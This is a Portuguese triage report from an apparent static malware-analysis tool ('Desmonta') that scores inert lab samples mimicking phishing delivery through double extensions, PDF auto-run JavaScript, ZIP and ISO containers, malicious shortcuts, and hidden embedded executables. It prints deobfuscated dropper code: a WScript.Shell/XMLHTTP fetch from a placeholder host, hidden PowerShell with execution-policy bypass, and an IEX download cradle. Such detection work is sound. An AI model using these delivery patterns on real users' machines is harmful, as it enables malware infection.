# Relatório de triagem — Desmonta 1.0.0
_Gerado em 14/12/2026 10:58_

| Veredito | Pontos | Arquivo | Tipo real | SHA-256 |
|---|---|---|---|---|
| SEM INDÍCIOS | 0 | `samples/geradas/01_nota_fiscal.txt` | Arquivo de texto | `50ff5c89f93f073204c51272d34adc622711dacf2d14cfc1e1a39dd066f6b7a3` |
| SUSPEITO | 53 | `samples/geradas/02_fatura.pdf.exe` | Executável Windows (PE/MZ) | `81a618f21cb87db9076134e70388b6e9cb7c2106739011b6a51772d22cae06b7` |
| ALTO RISCO | 100 | `samples/geradas/03_boleto.pdf` | Documento PDF | `163d7b113fbafa063c2d3862b7bfe1842f1a2c44313ee8d2c2983f2cb98f87ce` |
| ALTO RISCO | 100 | `samples/geradas/04_pedido.zip` | Arquivo ZIP | `11745ca7b5d74d71b8554c77a72577695497e11350da3a32805f13986604c518` |
| ALTO RISCO | 100 | `samples/geradas/04_pedido.zip!/nota_fiscal_2026.js` | Script/texto (.js) | `50148c5db599e396065ec9691bd800ac05abdfd4fe10995da9ae33150f07cdbe` |
| SUSPEITO | 35 | `samples/geradas/05_contrato.docx` | Documento Word (OOXML) | `7d9e70db507affafed6fbe9e2c4b19de0175c74ed71652cf0d91cf82669d0013` |
| ALTO RISCO | 85 | `samples/geradas/06_foto_ferias.jpg` | Arquivo de texto | `168120ae6bdacb15893ba4aae6df1aea460d1b18bb5a06323b46fa476a06dad7` |
| ALTO RISCO | 65 | `samples/geradas/07_wallpaper.png` | Imagem PNG | `fbfe828986a66daeca2acbfc32003cc388719d9bf7371a29f042a3ecc9727a5e` |
| BAIXO | 18 | `samples/geradas/07_wallpaper.png!/[xor-0x5a@0x46].bin` | Executável Windows (PE/MZ) | `81a618f21cb87db9076134e70388b6e9cb7c2106739011b6a51772d22cae06b7` |
| BAIXO | 10 | `samples/geradas/08_dados.bin` | Binário sem assinatura conhecida | `96d92acbaa9bb70095b27e669c8e317d8b5d20e0606543776dfb41254cfd52de` |
| ALTO RISCO | 100 | `samples/geradas/09_entrega.zip` | Arquivo ZIP | `a1ad8195367ae8cce7b04d99cd42b9d4ec14041e788bcd410f7b4e0c06d68eef` |
| SEM INDÍCIOS | 0 | `samples/geradas/09_entrega.zip!/LEIA-ME.txt` | Arquivo de texto | `0873a69a51607114d683847bbe3a76819034a6b542ea0cc01e36caafda779436` |
| ALTO RISCO | 100 | `samples/geradas/09_entrega.zip!/pedido.zip` | Arquivo ZIP | `11745ca7b5d74d71b8554c77a72577695497e11350da3a32805f13986604c518` |
| ALTO RISCO | 100 | `samples/geradas/09_entrega.zip!/pedido.zip!/nota_fiscal_2026.js` | Script/texto (.js) | `50148c5db599e396065ec9691bd800ac05abdfd4fe10995da9ae33150f07cdbe` |
| ALTO RISCO | 80 | `samples/geradas/10_config.txt` | Arquivo de texto | `293f3237cec14efff461379ef82d89cf89edd48dda03c92480e5e33730fccdcf` |
| BAIXO | 18 | `samples/geradas/10_config.txt!/[base64@0x4c].bin` | Executável Windows (PE/MZ) | `81a618f21cb87db9076134e70388b6e9cb7c2106739011b6a51772d22cae06b7` |
| ALTO RISCO | 65 | `samples/geradas/11_eicar.com` | Arquivo de texto | `275a021bbfb6489e54d471899f7db9d1663fc695ec2fe2a2c4538aabf651fd0f` |
| ALTO RISCO | 100 | `samples/geradas/13_curriculo.pdf.lnk` | Atalho do Windows (LNK) | `d369acd62894b58e074094bcca7415bfea4c7b5007ebc93131fbb34b17f4bc2b` |
| ALTO RISCO | 100 | `samples/geradas/14_documentos.iso` | Imagem de disco ISO | `bb70f46ab8e38512c3c79ddc857dd38b024ba2d96ea1fda937882302c5f198fe` |
| SEM INDÍCIOS | 0 | `samples/geradas/14_documentos.iso!/LEIA.txt` | Arquivo de texto | `a4b760b2ead279bcd17c46e7893d7145b2c2fe9452f378f7109960debd327bef` |
| ALTO RISCO | 100 | `samples/geradas/14_documentos.iso!/Curriculo.pdf.lnk` | Atalho do Windows (LNK) | `d369acd62894b58e074094bcca7415bfea4c7b5007ebc93131fbb34b17f4bc2b` |

## `samples/geradas/02_fatura.pdf.exe` — SUSPEITO (53)

- Tipo real: Executável Windows (PE/MZ) | extensão: `.exe` | entropia: 6.087
- MD5 `19d621a4b2d26d8fa8002548a1b04a32` · SHA-1 `0d0c5e3b06f56ad12a77da46ab3fdab81acda628`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 35 | Dupla extensão: parece '.pdf', mas é '.exe' | T1036.007 | 02_fatura.pdf.exe |
| 8 | Executável SEM assinatura digital | T1553.002 |  |
| 3 | APIs de resolução dinâmica de APIs | T1027.007 | GetProcAddress, LoadLibraryW |
| 3 | Nome original declarado é 't64.exe' (arquivo foi renomeado) |  |  |
| 2 | APIs de execução de comandos | T1106 | CreateProcessW |
| 1 | APIs de anti-debug | T1622 | IsDebuggerPresent |
| 1 | APIs de checagem de tempo (anti-sandbox) | T1497.003 | GetTickCount |

## `samples/geradas/03_boleto.pdf` — ALTO RISCO (100)

- Tipo real: Documento PDF | extensão: `.pdf` | entropia: 5.068
- MD5 `65a5c37ac94b42fb63cb12c12027dc0e` · SHA-1 `04606017c63bc376c69c5fa028636e2f4a0aeeb7`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 25 | Regra YARA: PDF_Conteudo_Ativo | T1204.002 | PDF com JavaScript/Launch disparado na abertura [$js2@0xfc, $o1@0x36] |
| 20 | Nomes de objetos PDF ofuscados com #hex (ex.: /J#61vaScript) | T1027 |  |
| 20 | PDF contém JavaScript | T1059.007 | 1 ocorrência(s) |
| 15 | Combinação JavaScript + OpenAction: código roda assim que o PDF abre | T1204.002 |  |
| 10 | PDF contém código JS | T1059.007 | 1 ocorrência(s) |
| 10 | PDF executa uma ação ao abrir (/OpenAction) | T1204.002 | 1 ocorrência(s) |

## `samples/geradas/04_pedido.zip` — ALTO RISCO (100)

- Tipo real: Arquivo ZIP | extensão: `.zip` | entropia: 7.385
- MD5 `ab147cdfcf71e618ff92103171dfad1a` · SHA-1 `6e6ebe5cbc953541b9e2871f237a2430ff1c3943`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 10 | Contêiner entrega 1 arquivo(s) executável(is)/script(s) | T1204.002 | nota_fiscal_2026.js |
| 10 | Poucos arquivos e um deles executável: padrão de entrega de malware | T1566.001 |  |

## `samples/geradas/04_pedido.zip!/nota_fiscal_2026.js` — ALTO RISCO (100)

- Tipo real: Script/texto (.js) | extensão: `.js` | entropia: 5.51
- MD5 `0c9f1ab80b624421cb0a2d4973523551` · SHA-1 `c9bacae100acd26053df1c3f3d242f559e1710b1`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 25 | PowerShell com comando codificado (-enc) | T1059.001 | oleto.ps1", false);   sh.Run("powershell -nop -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgACcAQQBtAG8AcwB0AHIA |
| 25 | Regra YARA: PowerShell_EncodedCommand | T1027 | PowerShell com -EncodedCommand e janela oculta [$ps@0x16e, $enc@0x192, $hid@0x17e] |
| 25 | Regra YARA: JS_VBS_Dropper_Pattern | T1059.007 | Script WSH que cria shell e grava/roda arquivos [$a1@0xdd, $a2@0xce, $b1@0x168] |
| 15 | PowerShell com janela oculta | T1564.003 | e);   sh.Run("powershell -nop -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgAC |
| 15 | Bypass da política de execução do PowerShell | T1059.001 | un("powershell -nop -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgACcAQQBtAG8AcwB0 |
| 15 | Objeto COM de execução de comandos | T1059.005 | var sh = new ActiveXObject("WScript.Shell");   var x = new ActiveXObject("MSXML2.XMLHTTP"); |
| 10 | 3 camada(s) de ofuscação revertida(s) estaticamente | T1140 | PowerShell -EncodedCommand (Base64 + UTF-16LE), String.fromCharCode, Concatenação de strings desfeita |
| 8 | Criação de objeto ActiveX/COM | T1059 | nota fiscal"):   var sh = new ActiveXObject("WScript.Shell");   var x = new ActiveXObject("MS |
| 5 | Extensão '.js' é executada diretamente pelo Windows |  |  |

**Desofuscado — PowerShell -EncodedCommand (Base64 + UTF-16LE):**
```
Write-Host 'Amostra inerte do laboratorio Desmonta'
```

**Desofuscado — String.fromCharCode:**
```
powershell
```

**Desofuscado — Concatenação de strings desfeita:**
```
// AMOSTRA INERTE DO LABORATÓRIO DESMONTA — a única instrução real é o Echo no final.
/*
  Imitação didática de um dropper JavaScript (padrão visto em campanhas de "nota fiscal"):
  var sh = new ActiveXObject("WScript.Shell");
  var x = new ActiveXObject("MSXML2.XMLHTTP");
  x.open("GET", "http://cdn-notas.exemplo.invalid/boleto.ps1", false);
  sh.Run("powershell -nop -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgACcAQQBtAG8AcwB0AHIAYQAgAGkAbgBlAHIAdABlACAAZABvACAAbABhAGIAbwByAGEAdABvAHIAaQBvACAARABlAHMAbQBvAG4AdABhACcA ", 0);
  var k = String.fromCharCode(112,111,119,101,114,115,104,101,108,108);
  var p = "Wscript.Shell";
*/
WScript.Echo("Amostra de laboratorio do Desmonta - nada foi executado.");

```

**IOCs:**
- urls: `http://cdn-notas.exemplo.invalid/boleto.ps1`

## `samples/geradas/05_contrato.docx` — SUSPEITO (35)

- Tipo real: Documento Word (OOXML) | extensão: `.docx` | entropia: 7.253
- MD5 `cf0656bd8066099dd06d24a5925b72e0` · SHA-1 `929e576971b7d5a5e7725b3a41f9c4ebb7898827`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 35 | Template remoto (template injection): baixa a macro ao abrir | T1221 | http://modelos.exemplo.invalid/contrato.dotm |

## `samples/geradas/06_foto_ferias.jpg` — ALTO RISCO (85)

- Tipo real: Arquivo de texto | extensão: `.jpg` | entropia: 5.146
- MD5 `955a1da9688cff13b12204803fdebceb` · SHA-1 `93ef403ea21df4bff387e0bc592757626e84f3aa`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 30 | Regra YARA: PowerShell_Download_Cradle | T1059.001 | PowerShell que baixa e executa conteúdo da internet [$ps@0x18, $d1@0x82, $d4@0x73] |
| 20 | Arquivo é texto/script, mas finge ser '.jpg' | T1036.008 |  |
| 20 | Função de download (download cradle) | T1105 | alid/a.ps1' # IEX (New-Object Net.WebClient).DownloadString($u) Write-Host 'Amostra inerte do |
| 15 | Invoke-Expression (executa texto como código) | T1059.001 | /img.exemplo.invalid/a.ps1' # IEX (New-Object Net.WebClient).DownloadString($u) Wri |

**IOCs:**
- urls: `http://img.exemplo.invalid/a.ps1`

## `samples/geradas/07_wallpaper.png` — ALTO RISCO (65)

- Tipo real: Imagem PNG | extensão: `.png` | entropia: 6.089
- MD5 `5ebdd6e0e119eaf757274163ce6c7ba2` · SHA-1 `a0f8c4180900b89f200f4dd24e7ddbf03e2cb07e`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 50 | Executável cifrado com XOR de 1 byte (chave 0x5a) | T1027.013 | stub DOS cifrado no offset 0x94 |
| 15 | 108032 bytes escondidos depois do fim do PNG | T1027.003 | início: 1700ca5a595a5a5a5e5a5a5aa5a55a5a \| entropia 6.09 |

## `samples/geradas/07_wallpaper.png!/[xor-0x5a@0x46].bin` — BAIXO (18)

- Tipo real: Executável Windows (PE/MZ) | extensão: `.bin` | entropia: 6.087
- MD5 `19d621a4b2d26d8fa8002548a1b04a32` · SHA-1 `0d0c5e3b06f56ad12a77da46ab3fdab81acda628`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 8 | Executável SEM assinatura digital | T1553.002 |  |
| 3 | APIs de resolução dinâmica de APIs | T1027.007 | GetProcAddress, LoadLibraryW |
| 3 | Nome original declarado é 't64.exe' (arquivo foi renomeado) |  |  |
| 2 | APIs de execução de comandos | T1106 | CreateProcessW |
| 1 | APIs de anti-debug | T1622 | IsDebuggerPresent |
| 1 | APIs de checagem de tempo (anti-sandbox) | T1497.003 | GetTickCount |

## `samples/geradas/08_dados.bin` — BAIXO (10)

- Tipo real: Binário sem assinatura conhecida | extensão: `.bin` | entropia: 7.997
- MD5 `8d0ce0af2d35b1044daa7f09ddc6162c` · SHA-1 `e3d68382ddff42323b158b8edf1ee6e34cc93cda`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 10 | Binário sem formato conhecido e totalmente aleatório (payload cifrado?) | T1027 |  |

## `samples/geradas/09_entrega.zip` — ALTO RISCO (100)

- Tipo real: Arquivo ZIP | extensão: `.zip` | entropia: 7.372
- MD5 `4de08aae42e429037e8436eed3e0ae03` · SHA-1 `01f15062a72ca1affc3646c533efb12ee8ee1492`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 5 | Contêiner dentro de contêiner (camadas para driblar filtros) | T1027 |  |

## `samples/geradas/09_entrega.zip!/pedido.zip` — ALTO RISCO (100)

- Tipo real: Arquivo ZIP | extensão: `.zip` | entropia: 7.385
- MD5 `ab147cdfcf71e618ff92103171dfad1a` · SHA-1 `6e6ebe5cbc953541b9e2871f237a2430ff1c3943`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 10 | Contêiner entrega 1 arquivo(s) executável(is)/script(s) | T1204.002 | nota_fiscal_2026.js |
| 10 | Poucos arquivos e um deles executável: padrão de entrega de malware | T1566.001 |  |

## `samples/geradas/09_entrega.zip!/pedido.zip!/nota_fiscal_2026.js` — ALTO RISCO (100)

- Tipo real: Script/texto (.js) | extensão: `.js` | entropia: 5.51
- MD5 `0c9f1ab80b624421cb0a2d4973523551` · SHA-1 `c9bacae100acd26053df1c3f3d242f559e1710b1`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 25 | PowerShell com comando codificado (-enc) | T1059.001 | oleto.ps1", false);   sh.Run("powershell -nop -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgACcAQQBtAG8AcwB0AHIA |
| 25 | Regra YARA: PowerShell_EncodedCommand | T1027 | PowerShell com -EncodedCommand e janela oculta [$ps@0x16e, $enc@0x192, $hid@0x17e] |
| 25 | Regra YARA: JS_VBS_Dropper_Pattern | T1059.007 | Script WSH que cria shell e grava/roda arquivos [$a1@0xdd, $a2@0xce, $b1@0x168] |
| 15 | PowerShell com janela oculta | T1564.003 | e);   sh.Run("powershell -nop -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgAC |
| 15 | Bypass da política de execução do PowerShell | T1059.001 | un("powershell -nop -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgACcAQQBtAG8AcwB0 |
| 15 | Objeto COM de execução de comandos | T1059.005 | var sh = new ActiveXObject("WScript.Shell");   var x = new ActiveXObject("MSXML2.XMLHTTP"); |
| 10 | 3 camada(s) de ofuscação revertida(s) estaticamente | T1140 | PowerShell -EncodedCommand (Base64 + UTF-16LE), String.fromCharCode, Concatenação de strings desfeita |
| 8 | Criação de objeto ActiveX/COM | T1059 | nota fiscal"):   var sh = new ActiveXObject("WScript.Shell");   var x = new ActiveXObject("MS |
| 5 | Extensão '.js' é executada diretamente pelo Windows |  |  |

**Desofuscado — PowerShell -EncodedCommand (Base64 + UTF-16LE):**
```
Write-Host 'Amostra inerte do laboratorio Desmonta'
```

**Desofuscado — String.fromCharCode:**
```
powershell
```

**Desofuscado — Concatenação de strings desfeita:**
```
// AMOSTRA INERTE DO LABORATÓRIO DESMONTA — a única instrução real é o Echo no final.
/*
  Imitação didática de um dropper JavaScript (padrão visto em campanhas de "nota fiscal"):
  var sh = new ActiveXObject("WScript.Shell");
  var x = new ActiveXObject("MSXML2.XMLHTTP");
  x.open("GET", "http://cdn-notas.exemplo.invalid/boleto.ps1", false);
  sh.Run("powershell -nop -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgACcAQQBtAG8AcwB0AHIAYQAgAGkAbgBlAHIAdABlACAAZABvACAAbABhAGIAbwByAGEAdABvAHIAaQBvACAARABlAHMAbQBvAG4AdABhACcA ", 0);
  var k = String.fromCharCode(112,111,119,101,114,115,104,101,108,108);
  var p = "Wscript.Shell";
*/
WScript.Echo("Amostra de laboratorio do Desmonta - nada foi executado.");

```

**IOCs:**
- urls: `http://cdn-notas.exemplo.invalid/boleto.ps1`

## `samples/geradas/10_config.txt` — ALTO RISCO (80)

- Tipo real: Arquivo de texto | extensão: `.txt` | entropia: 5.102
- MD5 `c190a5ba152dc8c353253d7bb3d0f434` · SHA-1 `760d9e81e199ec86c6ae91fb39008fc2d292fd47`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 40 | Executável codificado em Base64 (offset 0x4c, 108032 bytes) | T1027 |  |
| 30 | Regra YARA: PE_Em_Base64 | T1027 | Cabeçalho MZ codificado em Base64 (TVqQ / TVpQ / TVoA) [$b1@0x4c] |
| 10 | Linha com 144049 caracteres (código esmagado/ofuscado) | T1027 |  |

## `samples/geradas/10_config.txt!/[base64@0x4c].bin` — BAIXO (18)

- Tipo real: Executável Windows (PE/MZ) | extensão: `.bin` | entropia: 6.087
- MD5 `19d621a4b2d26d8fa8002548a1b04a32` · SHA-1 `0d0c5e3b06f56ad12a77da46ab3fdab81acda628`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 8 | Executável SEM assinatura digital | T1553.002 |  |
| 3 | APIs de resolução dinâmica de APIs | T1027.007 | GetProcAddress, LoadLibraryW |
| 3 | Nome original declarado é 't64.exe' (arquivo foi renomeado) |  |  |
| 2 | APIs de execução de comandos | T1106 | CreateProcessW |
| 1 | APIs de anti-debug | T1622 | IsDebuggerPresent |
| 1 | APIs de checagem de tempo (anti-sandbox) | T1497.003 | GetTickCount |

## `samples/geradas/11_eicar.com` — ALTO RISCO (65)

- Tipo real: Arquivo de texto | extensão: `.com` | entropia: 4.872
- MD5 `44d88612fea8a8f36de82e1278abb02f` · SHA-1 `3395856ce81f2b7382dee72602f798b642f14140`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 60 | Regra YARA: EICAR_Arquivo_Teste |  | Arquivo de teste padrão EICAR (não é malware, existe para testar antivírus) [$e@0x0] |
| 5 | Extensão '.com' é executada diretamente pelo Windows |  |  |

## `samples/geradas/13_curriculo.pdf.lnk` — ALTO RISCO (100)

- Tipo real: Atalho do Windows (LNK) | extensão: `.lnk` | entropia: 3.013
- MD5 `0dd3427dab5913ca209e43b05e105a9f` · SHA-1 `c069809fe0d8610a47e646dac1cc3c87fbdf1179`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 35 | Dupla extensão: parece '.pdf', mas é '.lnk' | T1036.007 | 13_curriculo.pdf.lnk |
| 30 | Atalho aponta para interpretador/LOLBin em vez de um documento | T1204.002 | C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe \|                                                             |
| 30 | Regra YARA: LNK_Executa_Interpretador | T1204.002 | Atalho .lnk que chama PowerShell/cmd/mshta [$p1@0x82] |
| 15 | Argumentos com muitos espaços (escondem o comando na janela de propriedades) | T1036 |  |
| 15 | PowerShell com janela oculta | T1564.003 | -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgAC |
| 15 | Bypass da política de execução do PowerShell | T1059.001 | -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgACcAQQBtAG8AcwB0 |
| 5 | Extensão '.lnk' é executada diretamente pelo Windows |  |  |

## `samples/geradas/14_documentos.iso` — ALTO RISCO (100)

- Tipo real: Imagem de disco ISO | extensão: `.iso` | entropia: 0.348
- MD5 `5b7920dd7723f8ea02712b5a1feae6b7` · SHA-1 `e494c788c2b9add2afd4fbe4bb5d9a9f164e018e`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 15 | PowerShell com janela oculta | T1564.003 | -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgAC |
| 15 | Bypass da política de execução do PowerShell | T1059.001 | -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgACcAQQBtAG8AcwB0 |
| 15 | Imagem ISO entregue como download: técnica clássica para driblar o Mark-of-the-Web (MOTW) | T1553.005 |  |
| 10 | Contêiner entrega 1 arquivo(s) executável(is)/script(s) | T1204.002 | Curriculo.pdf.lnk |
| 10 | Poucos arquivos e um deles executável: padrão de entrega de malware | T1566.001 |  |

## `samples/geradas/14_documentos.iso!/Curriculo.pdf.lnk` — ALTO RISCO (100)

- Tipo real: Atalho do Windows (LNK) | extensão: `.lnk` | entropia: 3.013
- MD5 `0dd3427dab5913ca209e43b05e105a9f` · SHA-1 `c069809fe0d8610a47e646dac1cc3c87fbdf1179`

| Peso | Achado | MITRE | Evidência |
|---|---|---|---|
| 35 | Dupla extensão: parece '.pdf', mas é '.lnk' | T1036.007 | Curriculo.pdf.lnk |
| 30 | Atalho aponta para interpretador/LOLBin em vez de um documento | T1204.002 | C:\Windows\System32\WindowsPowerShell\v1.0\powershell.exe \|                                                             |
| 30 | Regra YARA: LNK_Executa_Interpretador | T1204.002 | Atalho .lnk que chama PowerShell/cmd/mshta [$p1@0x82] |
| 15 | Argumentos com muitos espaços (escondem o comando na janela de propriedades) | T1036 |  |
| 15 | PowerShell com janela oculta | T1564.003 | -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgAC |
| 15 | Bypass da política de execução do PowerShell | T1059.001 | -w hidden -ep bypass -enc VwByAGkAdABlAC0ASABvAHMAdAAgACcAQQBtAG8AcwB0 |
| 5 | Extensão '.lnk' é executada diretamente pelo Windows |  |  |
